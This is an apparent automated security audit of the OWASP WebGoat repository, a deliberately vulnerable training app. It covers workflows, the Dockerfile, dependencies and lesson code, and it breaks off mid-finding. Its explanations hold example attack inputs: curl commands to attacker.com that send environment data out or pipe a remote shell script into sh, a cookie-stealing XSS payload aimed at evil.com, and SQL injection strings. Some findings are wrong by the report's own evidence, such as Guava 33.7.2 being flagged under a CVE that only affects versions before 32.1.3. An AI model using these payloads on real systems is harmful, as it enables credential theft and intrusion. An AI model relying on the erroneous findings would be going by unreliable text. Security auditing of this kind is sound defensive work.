
## .github/workflows/build.yml

### [MEDIUM] Unpinned Third-Party GitHub Actions (Mutable Tag References)

- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```yaml
            -   name: Pre-commit checks
                uses: pre-commit/action@v3.0.1
            -   name: pre-commit-c-lite
                uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The third-party actions `pre-commit/action@v3.0.1` and `pre-commit-ci/lite-action@v1.2.0` are referenced by mutable version tags rather than immutable commit SHAs. A tag can be moved by the action's maintainer (or by an attacker who compromises the upstream repository) to point to a different commit. This allows a supply-chain attacker to inject arbitrary malicious code into the CI pipeline, which runs with access to the repository's source code and secrets (e.g., `GITHUB_TOKEN`). The first-party actions (`actions/checkout@v7`, `actions/setup-python@v7`) are also tag-pinned but are lower risk since they are maintained by GitHub itself.

**Recommendation**: Pin all third-party actions to their full commit SHA (e.g., `pre-commit/action@<full-sha>`) and use a tool like Dependabot or Renovate to keep them updated.

## .github/workflows/release.yml

### [MEDIUM] GitHub Actions Script Injection via Unsanitized Tag Name

- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```yaml
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: The `github.ref_name` context variable is directly interpolated into a `run` shell script without being passed through an environment variable first. An attacker with permission to create tags (e.g., a compromised maintainer account or a malicious fork if the repository guard were bypassed) could create a tag with a crafted name such as `v1.0"; curl attacker.com/exfil?data=$(cat /proc/self/environ) #`. When the workflow executes, the tag name is expanded by the runner's shell *before* execution, allowing arbitrary command injection. This could lead to exfiltration of `GITHUB_TOKEN`, Docker Hub credentials, or supply-chain compromise of published artifacts.

**Fix**: Pass the value through an environment variable to prevent shell expansion:
```yaml
        - name: "Set labels"
          env:
            TAG_NAME: ${{ github.ref_name }}
          run: |
            echo "WEBGOAT_TAG_VERSION=${TAG_NAME}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${TAG_NAME}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```

---

### [MEDIUM] Mutable Action Tags Enable Supply-Chain Substitution

- **File**: `.github/workflows/release.yml:16`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
        - uses: actions/checkout@v7
```
(Also lines 37, 52, 55, 61, 74, 113, 121 referencing mutable tags like `@v3`, `@v4`, `@v4.7.0`, `@v7.3.0`, `@v1.5.0`, `@v1.4.0`)

- **Explanation**: All third-party actions are referenced by mutable version tags rather than immutable commit SHAs. If any upstream action repository is compromised (or a tag is force-pushed/moved), the malicious code will be pulled and executed with the workflow's `contents: write` and `pull-requests: write` permissions, as well as access to `GITHUB_TOKEN`, Docker Hub credentials, and the build environment. This is a well-documented supply-chain attack vector (see the `tj-actions/changed-files` compromise, 2024).

**Fix**: Pin all `uses:` references to full commit SHAs (e.g., `actions/checkout@<full-sha>`) and use tools like Dependabot or Renovate to manage updates.

## Dockerfile

### [MEDIUM] Excessive JVM `--add-opens` exposing internal APIs

- **File**: `Dockerfile:25`
- **CWE**: CWE-668 (Exposure of Resource to Wrong Sphere)
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/java.text=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: The `--add-opens` flags for `java.base/java.lang`, `java.base/java.lang.reflect`, `java.base/java.io`, and `sun.nio.ch` with `ALL-UNNAMED` grant every class on the classpath (including any third-party library or deserialization gadget) deep reflective access to core JDK internals. If an attacker achieves code execution (e.g., via a deserialization or expression-language injection vulnerability in the application), these flags remove the module-system barriers that would otherwise restrict access to sensitive classes such as `java.lang.ClassLoader`, `java.lang.ProcessBuilder`, `java.io.ObjectInputStream`, and NIO internals, making sandbox escapes and further exploitation significantly easier.

---

### [LOW] Wildcard COPY may include unintended artifacts

- **File**: `Dockerfile:14`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
COPY --chown=webgoat target/webgoat-*.jar /home/webgoat/webgoat.jar
```
- **Explanation**: The glob `webgoat-*.jar` can match multiple JAR files in the `target/` directory (e.g., `webgoat-8.2.3-SNAPSHOT-tests.jar`, `webgoat-8.2.3-SNAPSHOT-sources.jar`). If the build produces additional JARs, the last match wins and an unintended artifact (such as a sources or test JAR containing internal logic or test credentials) could be deployed as the running application. The filename should be pinned or the build should guarantee exactly one match.

---

### [LOW] No image digest pinning for base image

- **File**: `Dockerfile:2`
- **CWE**: CWE-1104 (Use of Unmaintained Third-Party Components)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced by a mutable tag (`25-jdk-noble`) without a content-addressable digest (`@sha256:…`). An attacker who compromises the upstream registry or performs a tag-replacement attack can substitute a malicious image that is pulled transparently on the next build, introducing backdoors or vulnerabilities into the deployed container. Pinning by digest ensures reproducible, tamper-evident builds.

## pom.xml

### [CRITICAL] Insecure Deserialization via XStream 1.4.5

- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
```
- **Explanation**: XStream 1.4.5 is vulnerable to multiple remote code execution (RCE) deserialization attacks (CVE-2021-21344 through CVE-2021-21351 and others). An attacker can craft malicious XML payloads that, when deserialized by XStream, execute arbitrary commands on the server. Although this is WebGoat (a deliberately vulnerable app), this version has well-known CVEs with public exploits that could be leveraged even in educational contexts to attack shared instances.

---

### [CRITICAL] Insecure Deserialization via Commons Collections 3.2.1

- **File**: `pom.xml:71`
- **CWE**: CWE-502
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Apache Commons Collections 3.2.1 is the classic gadget library for Java deserialization attacks. It contains `InvokerTransformer`, `ChainedTransformer`, and other classes that form the backbone of ysoserial-style exploit chains (e.g., `TransformerComparator`). When combined with any `readObject()` call on untrusted data, this enables arbitrary code execution. This is the dependency used in countless published Java deserialization exploits.

---

### [HIGH] Outdated JJWT 0.9.1 with Weak Cryptographic Defaults

- **File**: `pom.xml:80`
- **CWE**: CWE-327
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: JJWT 0.9.1 (released 2018) uses deprecated and weak signing APIs. It does not enforce algorithm validation by default, making tokens vulnerable to algorithm confusion attacks (e.g., `alg: none` or RS256→HS256 downgrade). The library also lacks support for modern JWT features and has known weaknesses in key handling. An attacker can forge or tamper with JWT tokens to bypass authentication or escalate privileges.

---

### [MEDIUM] Outdated Bouncy Castle 1.85 with Known Vulnerabilities

- **File**: `pom.xml:67`
- **CWE**: CWE-327
- **Evidence**:
```
<bouncycastle.version>1.85</bouncycastle.version>
```
- **Explanation**: Bouncy Castle 1.85 is affected by CVE-2024-29857 (certificate validation bypass via crafted OCSP responses) and CVE-2024-30171 (infinite loop / DoS via a side-channel in ECDSA). These can lead to authentication bypass or denial of service depending on how the cryptographic provider is used in the application.

---

### [MEDIUM] Outdated Guava 33.7.2-jre with Known Vulnerabilities

- **File**: `pom.xml:76`
- **CWE**: CWE-20
- **Evidence**:
```
<guava.version>33.7.2-jre</guava.version>
```
- **Explanation**: Guava versions prior to 32.1.3 are affected by CVE-2023-2976 (insecure temporary directory creation in `Files.createTempDirAndLock`). If the application uses Guava's file utility methods, an attacker with local access could exploit predictable temp file paths to tamper with application data or achieve privilege escalation.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] OS Command Injection via Deserialization
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method, which is automatically invoked during Java deserialization, executes a system command using `Runtime.getRuntime().exec(taskAction)`. The `taskAction` field is populated directly from the serialized byte stream. An attacker can craft a malicious serialized `VulnerableTaskHolder` object where `taskAction` is set to a command starting with "sleep" or "ping" (e.g., `"sleep 10 && curl attacker.com/shell.sh | sh"`). When the application deserializes this object, the attacker's command is executed with the privileges of the application.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [CRITICAL] CSRF Protection Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is explicitly disabled for the entire application. An attacker can craft a malicious page that, when visited by an authenticated user, performs state-changing requests (e.g., changing password, performing actions) on behalf of the user without their knowledge or consent.

### [HIGH] Insecure Password Storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97-98`
- **CWE**: CWE-256
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The application uses `NoOpPasswordEncoder`, which means passwords are stored and compared in plain text. If the database is compromised, all user passwords are immediately exposed. This violates secure password storage practices (should use BCrypt, Argon2, etc.).

### [MEDIUM] Security Headers Disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: All Spring Security default headers are disabled, including `X-Content-Type-Options`, `X-Frame-Options`, `X-XSS-Protection`, `Strict-Transport-Security`, and `Content-Security-Policy`. This makes the application vulnerable to clickjacking, MIME-sniffing attacks, and other client-side attacks.

### [MEDIUM] Unauthenticated Access to Actuator Endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```java
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: Spring Boot Actuator endpoints (`/actuator/**`) are publicly accessible without authentication. Depending on which endpoints are exposed (e.g., `/actuator/env`, `/actuator/heapdump`, `/actuator/configprops`), this can leak sensitive information such as environment variables, database credentials, session tokens, or allow remote code execution.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [CRITICAL] Mass Deletion of All Emails (Broken Access Control)

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:69`
- **CWE**: CWE-862
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `deleteAllMail()` endpoint calls `mailboxRepository.deleteAll()`, which deletes **every email in the entire mailbox** for **all users**, not just the authenticated user's emails. Any authenticated user (or potentially any user, depending on global security configuration) can invoke `DELETE /mail` and destroy all emails belonging to every other user in the system. The method does not accept an `Authentication` parameter and performs no ownership check. An attacker can exploit this by simply sending a `DELETE /mail` request, causing a complete denial of service for the mailbox feature across all users.

---

### [HIGH] Unauthenticated Email Injection (Broken Access Control)

- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60`
- **CWE**: CWE-862
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The `sendEmail` endpoint accepts an arbitrary `Email` object from the request body and persists it without any authorization check or validation of the `recipient` field. An attacker can send emails to **any user** by specifying an arbitrary recipient in the JSON payload. This enables phishing attacks within the application, spam, and social engineering. The endpoint does not verify that the authenticated user is the sender, nor does it restrict who can receive messages. Combined with the fact that the `mail` view renders email content, this can be used to inject malicious content (e.g., JavaScript if rendered without proper escaping) into other users' mailboxes.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] SQL Injection via Unparameterized Schema Creation

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The `username` value is concatenated directly into a SQL `CREATE SCHEMA` statement without any sanitization or parameterization. An attacker can register a username containing a double-quote character (e.g., `evil"; DROP TABLE users; --`) to break out of the quoted identifier context and execute arbitrary SQL. Since the connection runs with `dba` privileges (as indicated by the `authorization dba` clause), the attacker can perform any database operation—dropping tables, exfiltrating data, or escalating privileges.

### [HIGH] Insecure Password Storage Using NoOpPasswordEncoder

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94-99`
- **CWE**: CWE-256
- **Evidence**:
```java
/**
 * Resets the password of an existing user.
 *
 * @param username the username whose password should be reset
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 * @throws UsernameNotFoundException when the user does not exist
 */
public void resetPassword(String username, String newPassword) {
  WebGoatUser existing = userRepository.findByUsername(username);
  if (existing == null) {
    throw new UsernameNotFoundException("User not found: " + username);
  }
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
}
```
- **Explanation**: Passwords are stored in plain text (as confirmed by the Javadoc referencing `NoOpPasswordEncoder`). If the database is compromised or if credentials are exposed through any other channel (logs, backups, SQL injection), all user passwords are immediately readable. This violates fundamental credential storage security and makes credential-stuffing attacks trivial.

### [MEDIUM] Username Reflected in Welcome Email Without Sanitization

- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:65-66`
- **CWE**: CWE-79
- **Evidence**:
```java
.contents(
    "Hi "
        + username
        + ",\n\n"
        + "Welcome to WebGoat! This is your personal mailbox. Some lessons send you"
        + " e-mail (for example password reset links), and you will find those messages"
        + " right here.\n\n"
        + "Happy hacking,\n"
        + "The WebGoat team")
```
- **Explanation**: The `username` is embedded directly into the email body without any sanitization or encoding. If the mailbox content is rendered in an HTML context (e.g., a web-based email viewer), an attacker can register a username containing HTML/JavaScript payloads (e.g., `<script>document.location='https://evil.com/?c='+document.cookie</script>`) to achieve stored XSS against any user or administrator who views the mailbox.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken Authentication via Missing Key Validation in `verifyAccount`

- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java`:57
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```java
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The `verifyAccount` method validates the submitted security answers by checking them only if the corresponding keys (`secQuestion0`, `secQuestion1`) are present in the `submittedQuestions` map. It fails to enforce that these keys *must* be present. An attacker can bypass the security check by submitting a map that contains the correct number of entries (size 2) but uses arbitrary, incorrect keys (e.g., `{"foo": "bar", "baz": "qux"}`). Since the `containsKey` checks return false, the validation logic is skipped, and the method returns `true`, granting unauthorized access.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [CRITICAL] SQL Injection via String Concatenation in PreparedStatement

- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:44`
- **CWE**: CWE-89
- **Evidence**:
```java
    PreparedStatement statement =
        connection.prepareStatement(
            "select password from challenge_users where userid = '"
                + username_login
                + "' and password = '"
                + password_login
                + "'");
```
- **Explanation**: Although a `PreparedStatement` is used, the SQL query is constructed by directly concatenating unsanitized user-supplied input (`username_login` and `password_login`) into the query string. This completely defeats the purpose of a `PreparedStatement`, which relies on parameterized queries (`?` placeholders) to prevent injection. An attacker can supply crafted input (e.g., `' OR '1'='1' --`) in either parameter to alter the query's logic, bypass authentication, extract arbitrary data from the database, or execute destructive SQL commands. The `password_login` parameter is particularly dangerous as it is directly concatenated with no validation beyond a non-empty check.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA Key Generation with Small Fermat Prime Public Exponent

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:29-42`
- **CWE**: CWE-327
- **Evidence**:
```java
  private static final BigInteger[] FERMAT_PRIMES = {
    BigInteger.valueOf(3),
    BigInteger.valueOf(5),
    BigInteger.valueOf(17),
    BigInteger.valueOf(257),
    BigInteger.valueOf(65537)
  };

  public static KeyPair generateKeyPair()
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
    KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
    RSAKeyGenParameterSpec kpgSpec =
        new RSAKeyGenParameterSpec(
            2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The `generateKeyPair()` method randomly selects a public exponent from a set of Fermat primes that includes `3` and `5`. Using such small public exponents in RSA is a well-known cryptographic weakness. An exponent of 3 is vulnerable to Coppersmith's attack (for low-entropy or padded messages) and to Mironov's random-bit exposure attack. An exponent of 5 is similarly weak. If a key generated with one of these exponents is used to sign or encrypt sensitive data, an attacker with partial information or the ability to influence plaintext can recover the private key or forge signatures. The standard secure choice is `65537` (0x10001).

---

### [LOW] Private Key Material Written to Application Logs

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:74`
- **CWE**: CWE-532
- **Evidence**:
```java
        log.info("signe the signature with result: {}", signature);
```
- **Explanation**: The `signMessage` method logs the Base64-encoded RSA signature at `INFO` level. While the signature itself is not the private key, it is a cryptographic artifact that, combined with a known message (the `modulus` in the assignment context), can be used to verify guesses about the private key or to perform offline brute-force/cryptanalysis attacks. In a production application, logging cryptographic outputs at INFO level (which is typically persisted to log files and forwarded to centralized logging infrastructure) unnecessarily expands the attack surface. This should be restricted to `DEBUG` or `TRACE` level, or removed entirely.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of Insecure Random Number Generator (java.util.Random)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator that is not cryptographically secure. An attacker who observes a few outputs of `Random` can reconstruct its internal state and predict all future outputs. In this context, the secret selection is predictable, allowing an attacker to determine which secret will be chosen for a session and potentially bypass the hashing challenge. `java.security.SecureRandom` should be used instead.

---

### [MEDIUM] Use of Broken Hashing Algorithm (MD5)

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken and vulnerable to collision attacks. An attacker can find two different inputs that produce the same MD5 hash. Additionally, MD5 hashes of short, low-entropy strings (like those in `SECRETS`) can be trivially reversed using rainbow tables or brute-force, exposing the secret. A stronger hash algorithm (e.g., SHA-256 or SHA-3) should be used.

---

### [MEDIUM] Hardcoded Secrets in Source Code

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets are hardcoded as a public static constant in the source code. Anyone with access to the source (or the compiled bytecode) can read all possible secret values. Combined with the predictable `Random` usage, this makes the secrets fully recoverable. Secrets should be loaded from a secure configuration store or generated at runtime using a CSPRNG.

---

### [LOW] Sensitive Secrets Stored in HTTP Session Attributes

- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:44`
- **CWE**: CWE-522
- **Evidence**:
```java
request.getSession().setAttribute("md5Secret", secret);
// ...
request.getSession().setAttribute("sha256Secret", secret);
```
- **Explanation**: The plaintext secrets are stored as session attributes. If the session is exposed through session fixation, session hijacking, session serialization to disk, or any other session-related vulnerability, the secrets are directly leaked. Storing the plaintext secret in the session unnecessarily increases the attack surface; only the hash (or a reference) should be retained.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Deserialization of User-Controlled Input

- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
  try (ObjectInputStream ois =
      new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
    before = System.currentTimeMillis();
    Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and directly deserialized via `ObjectInputStream.readObject()` without any class filtering, allowlisting, or integrity verification. An attacker can supply a crafted serialized object that triggers arbitrary code execution through gadget chains present on the classpath (e.g., using classes from Apache Commons Collections, Spring Framework, or other libraries). This leads to **Remote Code Execution (RCE)** — the attacker can execute arbitrary commands on the server, exfiltrate data, pivot to internal networks, or fully compromise the application.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session ID Generation

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
// ...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are constructed from a sequentially incremented counter (`++id`) combined with a timestamp in milliseconds. The initial seed is derived from `java.util.Random`, which is a linear congruential generator whose internal state can be reconstructed from a small number of observed outputs. An attacker who observes a few session IDs can: (1) determine the current counter value and predict all future session IDs by simply incrementing, and (2) narrow the timestamp to a known millisecond range. This makes session hijacking trivial — an attacker can forge valid session IDs for other users without needing to intercept any traffic.

### [MEDIUM] Use of Non-Cryptographic Random Number Generator for Security-Sensitive Seed

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: `java.util.Random` is a 48-bit LCG that is not cryptographically secure. Its entire internal state can be recovered from approximately 2–3 consecutive outputs. Since this seed determines the starting point of all session IDs, an attacker who can observe or brute-force a few generated session IDs can reconstruct the seed and predict every subsequent session ID. `java.security.SecureRandom` should be used instead for any security-sensitive random value.

### [MEDIUM] Thread-Unsafe Shared Mutable State in Application-Scope Bean

- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```java
@ApplicationScope
@Component
public class HijackSessionAuthenticationProvider implements AuthenticationProvider<Authentication> {

  private Queue<String> sessions = new LinkedList<>();
```
- **Explanation**: The bean is annotated `@ApplicationScope` (a singleton shared across all threads), but `sessions` is a plain `LinkedList` with no synchronization. Concurrent requests from multiple users can corrupt the list's internal structure (e.g., lost nodes, infinite loops in iteration), potentially causing denial of service or, in adversarial conditions, allowing an attacker to manipulate which session IDs are considered valid, leading to authentication bypass.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) – Missing Authorization on Profile Update

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:40-51
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  // Certain roles can sometimes edit others' profiles, but we shouldn't just assume that and let
  // everyone, right?
  // Except that this is a vulnerable app ... so we will
  UserProfile currentUserProfile = new UserProfile(userId);
```
- **Explanation**: The endpoint accepts a `userId` path variable and directly uses it to construct a profile object and perform an update without verifying that the authenticated user (`authUserId`) is authorized to modify the profile of the requested `userId`. An attacker can supply any arbitrary `userId` in the URL path (e.g., `/IDOR/profile/2`) to modify another user's profile, including escalating their role and changing their color, leading to full account takeover or privilege escalation.

### [MEDIUM] Reflected Cross-Site Scripting (XSS) via User-Controlled Output

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java`:63
- **CWE**: CWE-79
- **Evidence**:
```java
return success(this)
    .feedback("idor.edit.profile.success1")
    .output(currentUserProfile.profileToMap().toString())
    .build();
```
- **Explanation**: The `currentUserProfile` object is constructed using the user-supplied `userId` path variable and `userSubmittedProfile` request body. The resulting map is converted to a string and returned in the response output without any context-aware encoding or sanitization. If the response is rendered in an HTML context (e.g., within a `<pre>` tag or similar in the WebGoat UI), an attacker can inject malicious JavaScript via the `userId` or profile fields, leading to session hijacking or actions performed on behalf of the victim.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [MEDIUM] Insecure Direct Object Reference (IDOR) – Missing Authorization Check

- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java`:43
- **CWE**: CWE-639
- **Evidence**:
```java
@GetMapping(
    path = "/IDOR/profile/{userId}",
    produces = {"application/json"})
@ResponseBody
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint `/IDOR/profile/{userId}` accepts a user-supplied `userId` path variable and directly uses it to retrieve and return a `UserProfile` object without verifying that the authenticated user is authorized to view the requested profile. An attacker can enumerate or guess other users' IDs and access their profile data by simply changing the `userId` in the URL. While the code includes a comment acknowledging the missing access control check, the vulnerability is real: the server processes the request and returns profile data (or a success response containing the profile) based solely on the supplied ID, enabling horizontal privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded Cryptographic Signing Key

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC-SHA512 signing key for JWTs is hardcoded as a plaintext string constant. An attacker who obtains the source code (or reverse-engineers the application) can extract this key and forge arbitrary JWT tokens with any claims (e.g., `"user": "Tom"`), completely bypassing authentication and authorization controls. This key is used in `Jwts.parser().setSigningKey(JWT_PASSWORD)` at lines 91 and 121, meaning any token signed with this key is trusted.

---

### [HIGH] Hardcoded Credentials

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```java
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
```
- **Explanation**: The login password is hardcoded as a public static constant. Anyone with access to the source code or decompiled bytecode can authenticate as the user "Jerry" (line 61) without needing to discover the password through other means. This also grants the attacker valid JWT tokens and refresh tokens.

---

### [MEDIUM] Expired JWT Tokens Accepted for Token Refresh

- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```java
} catch (ExpiredJwtException e) {
    user = (String) e.getClaims().get("user");
    refreshToken = (String) json.get("refresh_token");
}
```
